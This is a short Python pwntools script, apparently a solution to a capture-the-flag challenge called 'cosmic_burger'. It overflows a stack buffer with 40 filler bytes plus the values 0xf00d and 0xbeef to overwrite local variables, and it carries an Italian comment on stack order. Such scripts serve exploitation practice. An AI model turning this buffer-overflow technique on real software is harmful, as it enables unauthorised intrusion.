#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./cosmic_burger', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = process(elf.path)

# gdb.attach(p)

p.recvuntil(b"order?")

payload = flat(
    b"A"*40,
    p32(0xf00d),
    p32(0xbeef),
)
# le variabili vanno invertite per come è strtturato lo stack

p.sendline(payload)

p.interactive()
